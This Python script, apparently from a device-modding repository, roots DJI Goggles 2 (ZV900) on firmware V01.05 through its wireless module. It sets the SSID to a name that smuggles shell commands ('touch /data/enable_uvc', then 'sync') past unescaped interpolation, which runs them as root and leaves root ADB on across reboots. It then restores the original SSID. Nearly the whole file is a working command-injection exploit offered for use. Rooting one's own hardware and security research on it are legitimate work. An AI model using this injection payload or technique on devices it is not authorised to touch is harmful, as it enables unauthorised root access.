#!/usr/bin/env python3
"""zv900_ssid_root.py — Goggles 2 (ZV900) persistent root-ADB via SSID injection.

The wireless module (DUML 0x1b) interpolates the network name unescaped into a
shell command when the SSID is set (cmd set 0x07, id 0x08).  A name shaped like

    ' \\n touch /data/enable_uvc \\n '

executes the touch as root inside the module and leaves a marker file that
keeps root ADB enabled across reboots.  Version-gated: V01.05 (build
10.00.70.96) is affected; V01.14+ is not (GxVRX's build table).  The identity
probe (``python3 -m duml.cli identify``) must report "zv900 gl Ver.05" first.

Sequence (mirrors the public method; independent implementation on this
repository's own client):

  1. read the original SSID (07/07)
  2. inject ``touch /data/enable_uvc`` (07/08)
  3. inject ``sync`` (07/08)
  4. restore the original SSID
  5. verify the restore (07/07)

No flash is written; the only side effects are SSID changes (restored at the
end) and the marker file.  Re-plug the goggles afterwards and ADB comes up
rooted.  Run from tools/duml so ``python3 -m duml`` resolves, or pass
``--repo``; the module lives at tools/root/ for discovery but imports the
client by path.
"""
from __future__ import annotations

import argparse
import sys
import time
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "tools" / "duml"))

from duml.client import DumlClient  # noqa: E402
from duml.transport import UsbTransport  # noqa: E402

WIRELESS_MODULE = 0x1B
CMD_GET_SSID = (0x07, 0x07)
CMD_SET_SSID = (0x07, 0x08)
MARKER = "/data/enable_uvc"
MAX_SSID = 32  # bytes; the module's own limit per the GxVRX client


def _payload(text: str) -> bytes:
    b = text.encode()
    if len(b) > MAX_SSID:
        raise SystemExit(f"payload {len(b)} B exceeds the {MAX_SSID} B SSID limit")
    return b


def _ssid(client: DumlClient, timeout: float) -> bytes:
    r = client.request(WIRELESS_MODULE, *CMD_GET_SSID, timeout=timeout)
    if r is None:
        raise SystemExit("no reply to getSsid (07/07) — wrong module/fw or not a ZV900")
    return bytes(r.payload)


def _set_ssid(client: DumlClient, data: bytes, timeout: float) -> None:
    r = client.request(WIRELESS_MODULE, *CMD_SET_SSID, payload=data, timeout=timeout)
    if r is None:
        raise SystemExit("no reply to setSsid (07/08) — module refused")


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--timeout", type=float, default=2.0)
    ap.add_argument("--dry-run", action="store_true",
                    help="read the SSID and print the planned payloads, write nothing")
    args = ap.parse_args(argv)

    t = UsbTransport.find()
    print(f"# device: {t.describe() if hasattr(t, 'describe') else t}")
    c = DumlClient(t, reply_timeout=args.timeout)

    original = _ssid(c, args.timeout)
    print(f"[*] original SSID: {original!r} ({len(original)} B)")

    inject_touch = _payload(f"'\ntouch {MARKER}\n'")
    inject_sync = _payload("'\nsync\n'")
    print(f"[*] planned: {inject_touch!r} then {inject_sync!r} then restore")
    if args.dry_run:
        return 0

    _set_ssid(c, inject_touch, args.timeout)
    time.sleep(0.5)
    _set_ssid(c, inject_sync, args.timeout)
    time.sleep(0.4)

    _set_ssid(c, original, args.timeout)
    time.sleep(0.2)
    restored = _ssid(c, args.timeout)
    if restored != original:
        print(f"[!] SSID did not restore cleanly: {restored!r} — set it back manually")
        return 1
    print(f"[+] done: marker {MARKER} written, SSID restored to {original!r}")
    print("[+] re-plug the goggles; ADB should come up rooted")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
